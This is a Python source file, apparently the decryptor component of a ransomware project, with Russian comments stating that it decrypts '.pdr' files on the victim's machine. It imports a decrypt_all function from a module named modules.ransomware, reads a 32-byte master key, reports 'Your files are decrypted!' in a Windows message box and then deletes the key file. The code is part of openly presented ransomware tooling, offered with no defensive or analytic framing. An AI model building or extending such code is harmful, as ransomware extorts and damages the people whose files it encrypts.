"""
decrypt.py — расшифровывает файлы .pdr на машине жертвы.
Использование:
    decrypt.exe <master.bin> [--silent]
"""
import sys
import os
import time
import ctypes
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from modules.ransomware import decrypt_all

def msgbox(title: str, text: str, style: int = 0x40):
    """0x40 = MB_ICONINFORMATION"""
    try:
        ctypes.windll.user32.MessageBoxW(0, text, title, style)
    except Exception:
        pass

def main():
    silent = "--silent" in sys.argv
    args = [a for a in sys.argv[1:] if not a.startswith("--")]

    if len(args) < 1:
        if not silent:
            msgbox("decrypt", "usage: decrypt.exe <master.bin>")
        sys.exit(1)

    master_path = Path(args[0])
    if not master_path.exists():
        if not silent:
            msgbox("decrypt", f"master not found:\n{master_path}", 0x10)
        sys.exit(1)

    master = master_path.read_bytes()
    if len(master) != 32:
        if not silent:
            msgbox("decrypt", f"bad master length: {len(master)}", 0x10)
        sys.exit(1)

    t0 = time.time()
    n = decrypt_all(master)
    elapsed = time.time() - t0

    if not silent:
        msgbox(
            "Готово",
            f"Твои файлы расшифрованы!\n\n"
            f"Файлов: {n}\n"
            f"Время: {elapsed:.1f} сек",
            0x40,
        )

    # чистим master
    try:
        master_path.unlink(missing_ok=True)
    except Exception:
        pass

    sys.exit(0)

if __name__ == "__main__":
    main()
